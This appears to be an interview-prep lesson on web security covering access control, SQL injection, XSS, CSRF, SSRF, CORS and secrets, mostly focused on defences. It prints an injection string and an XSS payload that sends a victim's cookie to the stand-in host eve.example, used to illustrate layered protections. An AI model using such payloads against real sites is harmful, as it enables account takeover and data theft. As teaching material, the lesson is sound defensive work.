---
tags: ["XSS", "CSRF", "SQL injection", "SSRF", "CORS", "CSP"]
sources: [["OWASP Top 10: 2025", "https://top10.owasp.org/2025/0x00_2025-Introduction/", "2025"]]
---

As soon as a website is public, somebody will try to abuse it. Most attacks use a few well-known mistakes. These five come up in almost every interview. Two more are just as important in practice and stand at places 2 and 3 of the OWASP list of 2025: **wrong configuration** (an open storage bucket, a standard password, an error page with internals) and the **software supply chain** (see [supply chain](/lessons/software-supply-chain)).

## Five attacks you must be able to explain
**1. Broken access control.** You open `/invoices/42`. You change the number to 43 and see the invoice of somebody else. The server checked whether you are logged in, but not whether the invoice **belongs to you**. This is the most common serious mistake. Solution: check the owner with every access, on the server.

**2. SQL injection.** The program builds a query from text: `"... WHERE name = '" + input + "'"`. Somebody types `' OR '1'='1` and gets all rows. Solution: always use **parameterised queries**. The database then treats the input only as a value.

**3. XSS (cross-site scripting).** Somebody writes a comment with a `<script>`. If you output it without protection, it runs in the browser of every reader, with their rights. Solution: escape everything you output (frameworks such as React do this by default), and set a **Content Security Policy**, which says which scripts are allowed.

**4. CSRF (cross-site request forgery).** You are logged in to your bank. Another website secretly sends a form to the bank. The browser adds your cookie automatically. Solution: cookies with `SameSite`, and a secret token in each form.

**5. SSRF (server-side request forgery).** Your server loads a picture from an address that the user enters. Somebody enters an **internal** address and so reaches systems that are not public. Solution: allow only known targets and block internal addresses. This is harder than it sounds, see [SSRF and cloud keys](/lessons/ssrf-and-cloud-keys).

## One gap, followed to its end
A shop shows what somebody searched for: `<p>Results for: ${q}</p>`.

1. Eve searches for `<img src=x onerror="fetch('https://eve.example/?c='+document.cookie)">`.
2. The picture does not exist, so the browser runs her code, **as** the shop.
3. She sends the link to Ann. Ann clicks and is logged in. Her cookie travels to Eve.

What each layer would have done:

| Layer | Effect |
|---|---|
| Output escaped (`<` becomes `&lt;`) | The code is only text. **Finished here** |
| Cookie with `HttpOnly` | Eve cannot read it, but can still act as Ann in the page |
| Content Security Policy without inline code | The browser does not run it |
| Password again for important steps | Eve cannot change the email address |

**The first layer is the repair, the others are the net.** React escapes by itself, until somebody uses `dangerouslySetInnerHTML`, or puts a link from a user into `href`: `javascript:...` is also a link.

Test it in your own project: search for `innerHTML`, `dangerouslySetInnerHTML`, `v-html` and `| safe`. For each hit: where does the text come from?

## Interview questions
**Explain XSS and CSRF.** With XSS, foreign **code runs on your page**. With CSRF, a foreign page sends a **request in your name**, without seeing the answer. Protection against XSS: escape and CSP. Against CSRF: SameSite and a token.

**What does CORS protect, and what not?** CORS determines which other **websites** may read an answer of your server in the browser. It protects users in the browser. It does **not** protect your server: a program outside the browser ignores it.

**How would you check this endpoint for security?** Ask in this order: 1. Who may call it, and is this checked? 2. Does the object belong to the caller? 3. Are type, length and range of the inputs checked? 4. Do inputs go into a query, HTML, a command or an address? 5. Does the answer contain too much, such as password hashes? 6. Is there a limit for the number of calls? 7. Is it logged, without secrets?

**Where do secrets belong?** Into a secret manager, and best of all replaced by short-lived keys that are issued automatically. Environment variables are better than code, but they end up in logs, crash reports and child processes. Never into the repository or into code that reaches the browser. If one was published, replace it. Deleting it is not enough.

**What is a supply-chain attack?** Malicious code comes in through a package you use. Fix the versions with a lock file, check them automatically, and use as few packages as possible.
